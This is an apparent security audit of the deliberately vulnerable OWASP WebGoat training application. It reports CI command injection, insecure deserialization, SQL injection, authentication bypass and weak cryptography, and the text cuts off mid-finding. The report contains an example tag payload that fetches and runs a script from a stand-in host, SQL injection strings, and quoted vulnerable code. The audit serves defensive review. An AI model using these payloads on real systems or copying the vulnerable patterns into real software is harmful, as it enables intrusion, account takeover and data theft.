
## .github/workflows/build.yml

### [MEDIUM] Unpinned, mutable action tags used in CI workflow

- **File**: `.github/workflows/build.yml:19`
- **CWE**: CWE-494 (Download of Code Without Integrity Check)
- **Evidence**:
```
-   name: Checkout git repository
    uses: actions/checkout@v7
...
uses: pre-commit/action@v3.0.1
...
uses: pre-commit-ci/lite-action@v1.2.0
...
-   uses: actions/checkout@v7
```
- **Explanation**: The workflow references external actions by mutable major-version tags (`@v7`, `@v3.0.1`, `@v1.2.0`) rather than by immutable commit SHA. A tag can be re-pointed by the action maintainers (or, if the action/repository is compromised or transferred, by an attacker), causing the workflow to execute attacker-controlled code in the build pipeline — including on `pull_request` events against untrusted fork code, where the job runs `mvn verify` and pre-commit hooks against attacker-supplied content. Pinning to a full commit SHA (e.g., `actions/checkout@<sha> # v7`) would ensure the exact reviewed code is executed. This is especially relevant because the `build` job executes `mvn --no-transfer-progress verify` on PR-controlled code, so the supply-chain surface is directly attached to untrusted input.

### [LOW] No explicit `permissions` block restricting GITHUB_TOKEN

- **File**: `.github/workflows/build.yml:13`
- **CWE**: CWE-732 (Incorrect Permission Assignment for Critical Resource)
- **Evidence**:
```
jobs:
    pre-commit:
        name: Pre-commit check
        runs-on: ubuntu-latest
```
- **Explanation**: The workflow never sets `permissions:`, so `GITHUB_TOKEN` inherits the repository/organization default. On `push` to `main` and on PRs (where the token would be read-only by default only when the repo default is set to `read`), a permissive default grants write access (contents, packages, checks, etc.) to any step in the job — including the untrusted PR code executed by `mvn verify` in the build job. An explicit `permissions: contents: read` (or equivalent minimal scope) at the top level would confine the token. This is a defense-in-depth gap, not a standalone critical flaw.

_No vulnerabilities found._

## .github/workflows/release.yml

### [HIGH] Command injection via unsanitized `github.ref_name` in `run:` scripts
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
        - name: Build with Maven
          run: |
            mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: `github.ref_name` is attacker-influenceable (a tag name) and is interpolated directly into the shell `run:` script and into the `mvn` argument, with no quoting or validation. Git tag names allow characters such as `$`, `(`, `)`, `|`, `;`, and backticks (spaces and newlines are disallowed, but `$(...)` and `|` are not). An attacker with the ability to push tags to the repository can create a tag such as `v$(curl evil.example/x|sh)`; when the tag is pushed, the workflow runs the substituted script and executes the payload in the release job, which then has `DOCKERHUB_TOKEN` (publish rights), `GITHUB_TOKEN` with `contents: write`, and permission to create releases and docker images. The same value flows into `-DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}` (line 30), adding a second sink. Fix by passing the tag through the environment (`env:` block) and using it via `$VAR` in the shell instead of `${{ }}`, and by validating the value against a strict `v[0-9]+(.[0-9]+)*` pattern, quoting all uses.

### [HIGH] Supply-chain risk: third-party actions referenced by mutable version tags while handling release secrets
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-829
- **Evidence**:
```
      - name: "Create release"
        uses: softprops/action-gh-release@v3
        ...
        env:
          GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}
        - name: "Login to dockerhub"
          uses: docker/login-action@v4.7.0
          with:
            username: ${{ secrets.DOCKERHUB_USERNAME }}
            password: ${{ secrets.DOCKERHUB_TOKEN }}
        - name: "Build and push WebGoat"
          uses: docker/build-push-action@v7.3.0
        - name: "Push the changes to new branch"
          uses: devops-infra/action-commit-push@v1.5.0
        - name: Create PR
          uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: Every third-party action (e.g. `softprops/action-gh-release@v3`, `docker/login-action@v4.7.0`, `docker/build-push-action@v7.3.0`, `devops-infra/action-commit-push@v1.5.0`, `devops-infra/action-pull-request@v1.4.0`, plus `actions/checkout@v7`, `docker/setup-qemu-action@v4.2.0`, `docker/setup-buildx-action@v4`) is referenced by a mutable tag rather than a pinned commit SHA. A takeover/hijack of the publisher or the mutable tag (or a silent re-tag to point at malicious code) would run attacker-controlled code inside this release job with access to `DOCKERHUB_TOKEN` (docker image publish rights), `GITHUB_TOKEN` with `contents: write` and `pull-requests: write`, and the release environment — enabling arbitrary release/image publication, malicious releases, and PR/commit injection on the main branch. Pin every action to a full commit SHA (ideally verified against the trusted upstream repository) and avoid passing `GITHUB_TOKEN`/`DOCKERHUB_TOKEN` to actions that do not strictly require them.

## Dockerfile

### [LOW] Unpinned, mutable base image tag (supply-chain risk)
- **File**: `Dockerfile:2`
- **CWE**: CWE-1357 (Reliance on Compiler-Generated Code / unreviewed external dependencies — closest relevant: supply-chain reliance on an unverified floating tag)
- **Evidence**:
```
FROM docker.io/eclipse-temurin:25-jdk-noble
```
- **Explanation**: The base image is referenced by a floating tag only, with no SHA-256 digest pinning and no verified signature. The tag is mutable and can be moved to a different (potentially tampered or rebuilt) image between builds or by a compromised upstream registry, meaning the build is not reproducible and integrity of the toolchain cannot be guaranteed. In a deployment that is not the intended deliberately-insecure training environment, this weakens provenance/integrity of the image. (Note: this does not affect the shipped runtime behavior of the deliberately insecure WebGoat application itself.)

_No other exploitable weaknesses (injection, XSS, auth/session flaws, crypto misuse, hardcoded secrets, insecure deserialization, XXE, SSRF, path traversal, open redirect) are present in the Dockerfile. The application binds to 0.0.0.0, runs as the non-root `webgoat` user, and exposes ports by design, consistent with WebGoat's stated purpose. Actuator health exposure and the jar's intentional insecure behavior live in the application, not this Dockerfile._

## pom.xml

### [LOW] Unpinned OWASP dependency-check plugin resolves to a floating latest release
- **File**: `pom.xml:839`
- **CWE**: CWE-829
- **Evidence**:
```
            <plugin>
              <groupId>org.owasp</groupId>
              <artifactId>dependency-check-maven</artifactId>
              <configuration>
```
- **Explanation**: The `owasp` profile invokes `org.owasp:dependency-check-maven` with no `<version>`. Maven resolves the plugin from the remote repository at build time (latest/RELEASE), and the used version is not reproducible or pinned by the project. A compromised or altered latest artifact in the repository (or a malicious release published between CI runs) would be executed with the build's credentials — an undetected supply-chain injection vector in the security gate itself. The version should be pinned explicitly (and its checksums verified).

### [LOW] Jacoco plugin declared without a version despite an unused jacoco.version property
- **File**: `pom.xml:890`
- **CWE**: CWE-829
- **Evidence**:
```
  <jacoco.version>0.8.11</jacoco.version>
...
            <plugin>
              <groupId>org.jacoco</groupId>
              <artifactId>jacoco-maven-plugin</artifactId>
```
- **Explanation**: The build defines `<jacoco.version>0.8.11</jacoco.version>` (line 77) but the plugin in the `coverage` profile never references it — no `<version>` is set. The plugin therefore resolves to a floating latest from Maven Central, defeating the intended pinning and making the coverage/CI build non-reproducible and exposed to the same supply-chain risk as the unversioned OWASP plugin. Fix: add `<version>${jacoco.version}</version>`.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] Arbitrary OS command execution via Java deserialization
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-78 (OS Command Injection), enabled by CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
  46    private void readObject(ObjectInputStream stream) throws Exception {
  47      // unserialize data so taskName and taskAction are available
  48      stream.defaultReadObject();
  ...
  63      if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
  64          && taskAction.length() < 22) {
  65        log.info("about to execute: {}", taskAction);
  66        try {
  67          Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class uses a custom `readObject` that executes `taskAction` — a field populated directly from the deserialized stream — using `Runtime.getRuntime().exec()`. Any attacker who can get an instance of this class deserialized (e.g., via a stream endpoint, session/cache or queued-object pipeline that trusts the serialized form) controls the command executed. The guard is just `startsWith("sleep") || startsWith("ping")` plus a 22-character length limit; it does not validate or sanitize arguments and does not prevent command execution (e.g., `ping -c 1000 <host>` for network probing/DoS, `sleep` for resource exhaustion), and the length limit never blocks a valid command. The only real mean of defense (the 10-minute freshness window) is attacker-controlled too, since `requestedExecutionTime` is set to `now()` in the constructor the attacker's data replays. In short, deserialization of attacker-supplied bytes yields remote command execution in the JVM's context.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

### [MEDIUM] Unsanitized classpath resource loading in `lessonThymeleafTemplateResolver`
- **File**: `src/main/java/org/owasp/webgoat/container/MvcConfiguration.java:77`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
  @Bean
  public ITemplateResolver lessonThymeleafTemplateResolver(ResourceLoader resourceLoader) {
    var resolver =
        new FileTemplateResolver() {
          @Override
          protected ITemplateResource computeTemplateResource(
              IEngineConfiguration configuration,
              String ownerTemplate,
              String template,
              String resourceName,
              String characterEncoding,
              Map<String, Object> templateResolutionAttributes) {
            try (var is =
                resourceLoader.getResource("classpath:" + resourceName).getInputStream()) {
              return new StringTemplateResource(
                  new String(is.readAllBytes(), StandardCharsets.UTF_8));
            } catch (IOException e) {
              return null;
            }
          }
        };
    resolver.setOrder(1);
    return resolver;
  }
```
- **Explanation**: The anonymous `FileTemplateResolver` overrides `computeTemplateResource` to load `classpath:` + `resourceName` directly, without any validation of `resourceName` or enforcement of a base directory — defeating the path containment the standard `FileTemplateResolver` is designed to provide. Because WebGoat renders lesson templates selected from per-lesson paths (e.g. `/lessons/<lesson>/templates/...`), a template/resource name that is attacker-influenced can traverse or otherwise escape the intended `classpath:/lessons/...` area, causing the application to read and return arbitrary classpath resources (e.g., application configuration, lessons metadata, or bundled secrets) to the page that includes the template. `getResource()` only guards against `IOException`; any name that the loader resolves is returned as-is, so the containment check is effectively absent. Impact is bounded by what the name resolves to, but the class provides no safeguard against reading classpath resources beyond the lesson directory.

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Plaintext password storage / comparison (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-256
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: The security filter chain uses Spring Security's `NoOpPasswordEncoder`, which stores/compares credentials as plaintext. Any credential material handled through this chain (form login, OAuth2 credential flows) is effectively unencrypted, so any exposure (logs, database, memory dumps, error messages) yields usable passwords, and authentication can be bypassed/forged by anyone who can read the stored representation.

### [HIGH] CSRF protection disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF protection fully disabled, any state-changing request (login, mail POST, settings changes) can be triggered by a cross-site page via the victim's authenticated session cookies. An attacker can force authenticated users (or anyone who obtains a valid session) to perform unintended actions such as submitting to the mail endpoint or other state-changing routes.

### [HIGH] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-284
- **Evidence**:
```
"/proxy.pac",
"/registration",
"/register.mvc",
"/actuator/**")
    .permitAll()
```
- **Explanation**: All `/actuator/**` paths are permitted without any authentication. If actuator is enabled on the application, this exposes its endpoints (health, info, metrics, env, beans, mappings, etc.) to unauthenticated callers, leaking application configuration, internal routes, environment variables, and potentially data-bearing endpoints (e.g. `/actuator/env`, `/actuator/beans`), which can be used to further attack the application or its infrastructure.

### [MEDIUM] Unauthenticated mail POST endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-306
- **Evidence**:
```
.requestMatchers(HttpMethod.POST, "/mail")
.permitAll()
```
- **Explanation**: The comment states the mailbox receiving endpoint must accept POSTs from lessons without a session, so POST `/mail` is fully public. An unauthenticated attacker can submit arbitrary mail contents to the mailbox, enabling forged/spam/malicious mail injection into the system, abuse of the lesson/mail pipeline, or resource exhaustion through repeated submissions. (The GET side is authenticated, so the residual risk is on the write side.)

### [LOW] Security response headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
.headers(headers -> headers.disable())
```
- **Explanation**: Spring Security's default `Headers` configuration (HSTS, X-Content-Type-Options, X-Frame-Options, etc.) is entirely disabled. The application will not emit anti-clickjacking, MIME-sniffing, or transport-security protections, weakening the browser-side defenses against clickjacking, MIME-type confusion, and downgrade/cross-origin attacks.

Note: WebGoat is an intentionally vulnerable training application, so several of these controls are disabled by design for demonstration purposes. They are still real, exploitable weaknesses in the code as written and must not be reused as-is in any non-training deployment.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Unauthenticated delete-all mailbox endpoint wipes every user's mail

- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-284
- **Evidence**:
```
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: `deleteAllMail()` takes no parameters and performs no authentication or authorization check. It calls `mailboxRepository.deleteAll()`, which deletes every `Email` row in the repository — all recipients, all users, not just the caller's mailbox. Any client able to reach the endpoint (authenticated or not — the signature has no `Authentication` parameter and no `@PreAuthorize`) can send a single `DELETE /mail` request and permanently destroy all stored mail with no confirmation, no ownership scoping, and no audit trail.

### [MEDIUM] Unauthenticated, unauthorized `POST /mail` lets an arbitrary client inject/forge emails to any recipient

- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-284
- **Evidence**:
```
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
  // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The handler binds a full `Email` object directly from the request body with no authentication check, no ownership/recipient validation, and no restriction on the fields it sets. A caller can craft an `Email` with any `recipient` and any subject/body and have it persisted into that recipient's mailbox, i.e. forge messages on the platform's behalf (including messages intended to look legitimate to any other user). The client can also set fields such as the read flag, e.g. create unread mail in someone else's inbox or conceal mail, and there is no rate limiting. Only `time` is stamped server-side; everything else is client-controlled and trusted blindly.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] Unauthenticated password overwrite in `addUser`

- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:46`
- **CWE**: CWE-287 (Improper Authentication) / CWE-269 (Improper Privilege Management)
- **Evidence**:
```java
var userAlreadyExists = userRepository.existsByUsername(username);
var webGoatUser = userRepository.save(new WebGoatUser(username, password));

if (!userAlreadyExists) {
    userTrackerRepository.save(
        new UserProgress(username)); // if user previously existed it will not get another tracker
    createLessonsForUser(webGoatUser);
    sendWelcomeEmail(username);
}
```
- **Explanation**: The existence check only guards the side effects (tracker creation, schema setup, welcome email). The `userRepository.save(...)` call executes unconditionally, so calling `addUser(victimUsername, attackerPassword)` overwrites an existing user's credential with the attacker-supplied plaintext password. Any party able to invoke the user-creation path (e.g., a signup/registration endpoint) can take over any existing account by re-submitting its username; the `else` branch simply skips lessons/email, no exception or rejection is raised. Because the password is stored as-is (documented NoOpPasswordEncoder), the attacker-controlled value is immediately persisted and usable.

### [HIGH] SQL injection in schema creation

- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89 (Improper Neutralization of Special Elements used in an SQL Command — SQL Injection)
- **Evidence**:
```java
private void createLessonsForUser(WebGoatUser webGoatUser) {
  jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
  flywayLessons.apply(webGoatUser.getUsername()).migrate();
}
```
- **Explanation**: The username (attacker-controlled, e.g. via the registration flow) is concatenated directly into a DDL statement. A username containing a double quote breaks out of the quoted identifier (e.g. `foo"; DROP TABLE ...; --`), letting the caller run arbitrary SQL with the privileges of the connecting schema owner (`authorization dba`), provided the JDBC driver permits stacked statements. Even without stacked-statement support, the string can be crafted to mangle the statement and bypass validation. This compound service also feeds the same unvalidated username to the lesson/flyway path (`flywayLessons.apply(username)`), propagating the injection beyond the single DDL statement.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

Note: this file is part of OWASP WebGoat, a deliberately vulnerable training application, so the flaws below are the intended lesson content rather than a production defect. I still report them as requested, since the code is genuinely bypassable as written.

### [HIGH] Authentication bypass in `verifyAccount` (optional-key logic + loose size check)
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes) / CWE-287 (Improper Authentication)
- **Evidence**:
```
  if (submittedQuestions.containsKey("secQuestion0")
      && !submittedQuestions
          .get("secQuestion0")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion1")
      && !submittedQuestions
          .get("secQuestion1")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
    return false;
  }

  // else
  return true;
```
- **Explanation**: The only validation of the submitted data is a size comparison (`submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()`). The per-question checks are wrapped in `containsKey`, so a missing question is simply skipped. An attacker can submit a map with any 2 keys of their choosing (e.g. `{"foo": "anything", "bar": "anything"}`), which passes the size check, trips neither `containsKey` branch, and falls through to `return true`. Alternatively `{"secQuestion0": "Dr. Watson", "bogus": "x"}` passes (correct first answer, second question absent). Net effect: an attacker with no valid answers can pass account verification, bypassing the challenge entirely.

### [HIGH] Verification always checks against a hardcoded user, ignoring the `userId` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-287
- **Evidence**:
```
  public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
```
- **Explanation**: `userId` is never used. Every call verifies against the single hardcoded `verifyUserId` (1223445) and that user's stored answers. There is no per-user separation, so the method cannot authenticate any real user as themselves — whoever calls it is effectively verified against the fixed test credential set, and the correct user's identity is never established. Combined with the first flaw, the "verification" is entirely decorative.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [CRITICAL] SQL Injection via string concatenation into PreparedStatement query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
```
- **Explanation**: The `PreparedStatement` is never bound with attacker-controlled values; both `username_login` and `password_login` are concatenated directly into the SQL string. A `PreparedStatement` only protects values passed via `setString()`/`setInt()` etc., not values embedded at query-construction time, so this is a textbook SQL injection. Although `username_login` is gated by the `"Larry".equals(...)` check (so it is not directly injectable), `password_login` is fully attacker-controlled and concatenated unsanitized. A request to `POST /challenge/5` with `username_login=Larry` and `password_login=x' or '1'='1` yields a query that always matches, causing the `resultSet.next()` branch to succeed and the endpoint to return the challenge flag (`challenge.solved`). The same defect also allows full read access to the `challenge_users` table (e.g., union-based or blind injection) and, depending on the database, stacked actions. The fix is to use parameterized placeholders (`userid = ? and password = ?`) and bind both values, e.g. `statement.setString(1, username_login)` / `statement.setString(2, password_login)`.

_Note: this file is the intentionally vulnerable WebGoat training challenge ("Challenge 5"), so the weakness is by design in that context; it is reported here because the vulnerable pattern is present in the source._

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] RSA key generation uses small/weak Fermat-prime public exponents
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:42`
- **CWE**: CWE-327
- **Evidence**:
```
  private static final BigInteger[] FERMAT_PRIMES = {
    BigInteger.valueOf(3),
    BigInteger.valueOf(5),
    BigInteger.valueOf(17),
    BigInteger.valueOf(257),
    BigInteger.valueOf(65537)
  };
  ...
  RSAKeyGenParameterSpec kpgSpec =
      new RSAKeyGenParameterSpec(
          2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The key pair is generated with a small public exponent (e ∈ {3, 5, 17, 257} for ~80% of key generation runs) instead of the conventional 65537 (AQ, BCP 195-style guidance). With a small exponent, RSA is far more vulnerable to lattice/number-theoretic attacks (e.g., Hastad broadcast / low-exponent key-recovery attacks against related or known plaintext/signature scenarios) and weak ciphertext-malleability resistance, especially when raw RSA-style computations or non-randomized padding are involved. The standard safe option (`keyPairGenerator.initialize(2048)` / e=65537) is merely commented out rather than enforced. An attacker who observes ciphertexts/signatures produced by keys so generated gains a meaningful advantage over standard 2048-bit RSA with e=65537, undermining the integrity and confidentiality the key is meant to provide.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Unsalted MD5/SHA-256-with-tiny-public-wordlist hashing of secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-328
- **Evidence**:
```
public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
...
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
and `getHash()` (lines 83–88) applies the same construction to SHA-256:
```
MessageDigest md = MessageDigest.getInstance(algorithm);
md.update(secret.getBytes());
```
- **Explanation**: The stored artifact is a raw, unsalted digest over a 5-word, publicly known wordlist, so any exposed hash can be reversed in milliseconds (no salt/iteration/KDF, MD5 specifically is broken since 2004). Note: this is the intentionally vulnerable training design of the WebGoat lesson (the exposed MD5 hash exists to be cracked as the lesson exercise); it is not a real defense. Anyone holding the endpoint response plus the constant `SECRETS` can compute all 5 digests offline and recover the secret — but the lesson's deliberate lesson intent aside, this is not an acceptable construction for a real credential/secret verification path. Severity is moderate only because the wordlist is tiny and the values are held in the clear server-side rather than persisted as passwords. (Also observed: `getSha256` reads attribute `"sha256"` but writes `"sha256Hash"` (lines 53/57), so the hash/secret is regenerated on every GET rather than being stable — a functional defect, not an exploitable flaw, so not reported as a separate vulnerability.)

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [HIGH] Private key disclosed to the client over an unauthenticated endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:39`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```java
@RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
@ResponseBody
public String getPrivateKey(HttpServletRequest request)
    throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {

  String privateKey = (String) request.getSession().getAttribute("privateKeyString");
  if (privateKey == null) {
    KeyPair keyPair = CryptoUtil.generateKeyPair();
    privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
    request.getSession().setAttribute("privateKeyString", privateKey);
    request.getSession().setAttribute("keyPair", keyPair);
  }
  return privateKey;
}
```
- **Explanation**: Any client with a session can request `/crypto/signing/getprivate` and receive the full RSA private key in PEM plaintext (`return privateKey`). This is not scoped to the assignment flow or any role — it is a plain GET endpoint with no authorization check. If this code were deployed outside the training context (or reused beyond it), an attacker could download the key material and forge or decrypt anything signed/encrypted with it. This is the intentional weakness of the WebGoat signing lesson (students are meant to abuse insecure crypto), but as written it is a genuine secret-disclosure flaw: the signing key is materialized and returned to the wire instead of being kept server-side in a protected store.

Note on the remainder of the file: the `/crypto/signing/verify` endpoint constrains the attacker-supplied `modulus` to match the session's public-key modulus (including the `"00"` padding normalization) before calling `CryptoUtil.verifyMessage(...)`, so the modulus check itself is not bypassable via a substituted modulus from this code path; the signature is then verified against the real public key. I found no independent crypto-verification bypass or other injection/XSS/access-control flaw here. This code is WebGoat's deliberately insecure training target, so these issues are expected by design — the finding above is the one concrete weakness present in the source as written.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

Note: this file is part of OWASP WebGoat, a deliberately vulnerable training application, so the deserialization is by design. That does not change that the code contains a concrete, exploitable deserialization flaw as written — flagging it as requested.

### [HIGH] Unauthenticated untrusted-object deserialization
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
     new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter comes straight from the HTTP client (Base64-decoded) and is fed to a raw `ObjectInputStream.readObject()` with no allow-list, no `ObjectInputFilter`, and no validation of classes. An attacker can supply a serialized payload whose read triggers gadget-chain execution (e.g., via any gadget-capable classes on the classpath, such as common libraries like commons-collections/Spring/Hessian), achieving arbitrary code execution in the server process. The type check that follows (`o instanceof VulnerableTaskHolder`) happens only after deserialization has already occurred, so it cannot prevent the attack — it merely shapes the failure message. The lack of authentication/authorization on the `@PostMapping` endpoint means anyone can reach this path. Impact: unauthenticated remote code execution (or at minimum unintended object instantiation / resource exhaustion).

_No other vulnerabilities found in this file._

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session identifier generation enables session hijacking / fixation
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-330 (Use of Insufficiently Random Values) / CWE-338 (Use of Cryptographically Weak Pseudo-Random Number Generator)
- **Evidence**:
```
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session identifiers are built from a static, monotonically increasing counter concatenated with a millisecond timestamp. The initial value comes from `java.util.Random` (not a CSPRNG) and is static across the whole application. An attacker who can observe one session ID (e.g., via a leaked link, log, or a previous response) can compute the next IDs by incrementing the counter and estimating the timestamp, making it trivially possible to forge or hijack another user's session. Combined with the `authenticate()` logic (any `id` present in the `sessions` queue is accepted as authenticated without re-verification), this allows session fixation/hijacking. Note this is the intentional flaw of the "hijacksession" training lesson in the WebGoat project, but as written the mechanism is unsafe anywhere it is used outside that controlled teaching context.

### [MEDIUM] Session acceptance without re-authentication of the caller
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:40`
- **CWE**: CWE-384 (Session Identification/predictability) — combined with broken access control in `authenticate`
- **Evidence**:
```
if (StringUtils.isNotEmpty(authentication.getId())
    && sessions.contains(authentication.getId())) {
  authentication.setAuthenticated(true);
  return authentication;
}
```
- **Explanation**: The only check for an existing session is presence in the `sessions` queue; there is no proof of possession, expiry check, one-time-use, or binding of the session to the client. Any caller that can supply a known/guessed session ID (which the counter/timestamp scheme makes easy) is marked authenticated. The `sessions` collection also never expires entries and is only capped at 50 (`MAX_SESSIONS`, line 64-66), so IDs remain guessable and reusable for the lifetime of the process.

### [LOW] Non-thread-safe session queue
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:24`
- **CWE**: CWE-362 (Concurrent Execution using Shared Resource with Out-of-Sync Access)
- **Evidence**:
```
private Queue<String> sessions = new LinkedList<>();
```
- **Explanation**: The `@ApplicationScope` component is a singleton shared across requests, but `sessions` is a plain `LinkedList` mutated in `addSession()`/`getSessionsSize()` without synchronization or atomic collections. Concurrent requests can corrupt the queue, lose or duplicate session entries, and increase the likelihood of stale/duplicated IDs being accepted as valid. This is a reliability/integrity weakness rather than a standalone exploitable bug, but it undermines the session-management logic.

If this file is intended purely as the intentionally insecure WebGoat "hijacksession" teaching exercise, the above findings are the expected lesson behavior; they should not be used as-is in a production application.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure direct object reference / missing authorization on profile update
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key); related mass-assignment of privileged attributes (CWE-915)
- **Evidence**:
```
  @PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
  @ResponseBody
  public AttackResult completed(
      @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    ...
    UserProfile currentUserProfile = new UserProfile(userId);
    if (userSubmittedProfile.getUserId() != null
        && !userSubmittedProfile.getUserId().equals(authUserId)) {
      currentUserProfile.setColor(userSubmittedProfile.getColor());
      currentUserProfile.setRole(userSubmittedProfile.getRole());
```
